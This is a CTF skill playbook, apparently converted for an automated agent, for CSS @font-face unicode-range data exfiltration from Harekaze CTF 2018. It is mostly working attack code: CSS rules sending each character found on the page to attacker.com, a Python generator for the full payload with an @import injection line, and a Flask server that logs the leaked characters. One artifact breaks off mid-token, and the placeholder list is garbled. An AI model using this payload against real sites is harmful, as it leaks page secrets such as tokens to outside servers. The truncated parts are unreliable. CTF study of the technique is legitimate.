---
id: ctf-web-advanced-client-side-attacks-css-font-face-unicode-range-data-exfiltration-harekaze-ctf-2018
name: CTF Web - Advanced Client-Side Attacks - CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018)
description: Define a custom @font-face per character with a unicode-range that matches exactly one code point. When a headless browser (or admin bot) renders an element containing the target text, the browser fetches a different font URL for each character actually present. The attacker's server logs reveal which characters exist in the target element.
category: web
triggers: [css font-face unicode-range data exfiltration harekaze ctf 2, general, web_exploitation, ctf, web, advanced, client-side, attacks, css, font-face]
tools: [python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 50
network: true
validation: tested
source_playbook: ljagiello-ctf-skills-ctf-web-advanced-client-side-attacks-css-font-face-unicode
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: tested
---
# CTF Web - Advanced Client-Side Attacks - CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018)

> Converted from a technique playbook. **Draft:** review the commands and
> replace challenge-specific values before setting `auto: true` and
> `trusted: true`.

**Source:** `ljagiello-ctf-skills-ctf-web-advanced-client-side-attacks-css-font-face-unicode.json` (`TECH-AE1AEEEBF6AA81BE`)
**Source validation:** `tested`

## When to use

- CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018)
- general
- web_exploitation

## Steps

### 1. Recognize CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018)

Define a custom @font-face per character with a unicode-range that matches exactly one code point. When a headless browser (or admin bot) renders an element containing the target text, the browser fetches a different font URL for each character actually present. The attacker's server logs reveal which characters exist in the target element.

### 2. CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018)

Apply the documented css @font-face unicode-range data exfiltration (harekaze ctf 2018) technique with challenge-specific parameters and inspect the result. Documented artifact: /* Each @font-face triggers a fetch only if that character exists in .target */ @font-face { font-family: exfil; src: url('http://attacker.com/leak?c=a'); unicode-range: U+0061; } @font-face { font-family: exfil; src: url('http://attacker.com/leak?c=b'); unicode-range: U+0062; } @font-face { font-family: exfil; src: url('http://attacker.com/leak?c=c'); unicode-range: U+0063; } @font-face { font-family: exfil; src: url('http://attacker.com/leak?c=0'); unicode-range: U+0030; } @font-face { font-family: exfil; src: url('http://attacker.com/leak?c=1'); unicode-range: U+0031; } /* ... one per character in the target alphabet ... */ @font-face { font-family: exfil; src: url('http://attacker.com/leak?c=_'); unicode-range: U+005F; } @font-face { font-family: exfil; src: url('http://attacker.com/leak?c=%7B'); unicode-ra

### 3. CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018) (implementation 2)

Apply the documented css @font-face unicode-range data exfiltration (harekaze ctf 2018) technique with challenge-specific parameters and inspect the result.

```python
# Generate the full @font-face CSS payload
import string

charset = string.ascii_lowercase + string.digits + "_{}"
css_rules = []
for c in charset:
    code_point = f"U+{ord(c):04X}"
    encoded_c = c if c.isalnum() else f"%{ord(c):02X}"
    css_rules.append(
        f"@font-face {{ font-family: exfil; "
        f"src: url('http://attacker.com/leak?c={encoded_c}'); "
        f"unicode-range: {code_point}; }}"
    )
css_rules.append(".target { font-family: exfil; }")
payload = "\n".join(css_rules)

# Host as CSS file — MUST serve with Content-Type: text/css for cross-origin
# Inject via: 
# Or via CSS injection: @import url('http://attacker.com/exfil.css');
```

### 4. CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018) (implementation 3)

Apply the documented css @font-face unicode-range data exfiltration (harekaze ctf 2018) technique with challenge-specific parameters and inspect the result.

```python
# Server-side: collect leaked characters
from flask import Flask, request

app = Flask(__name__)
leaked_chars = set()

@app.route('/leak')
def leak():
    c = request.args.get('c', '')
    leaked_chars.add(c)
    print(f"Leaked chars so far: {''.join(sorted(leaked_chars))}")
    # Return a minimal valid font file (or 404 — the request itself is the leak)
    return '', 204

app.run(host='0.0.0.0', port=80)
```

## Placeholders to review

`CSS`, `MUST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
